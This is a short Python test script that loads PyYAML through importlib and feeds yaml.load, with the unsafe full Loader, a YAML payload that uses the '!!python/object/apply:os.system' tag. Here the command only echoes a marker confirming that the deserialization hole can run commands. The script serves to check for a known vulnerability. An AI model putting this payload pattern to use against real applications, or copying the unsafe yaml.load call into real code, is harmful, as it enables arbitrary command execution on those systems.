import importlib


print("Starting controlled importlib + PyYAML test...")

yaml = importlib.import_module("yaml")

print("DYNAMIC_IMPORT: yaml module loaded")
print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/apply:os.system ["echo RUNTIME_VULNERABLE_BEHAVIOR_CONFIRMED"]
"""

print("\nCalling yaml.load through dynamically imported module...")

result = yaml.load(payload, Loader=yaml.Loader)

print("\nRUNTIME_REACHED: yaml.load")
print("yaml.load returned:", result)
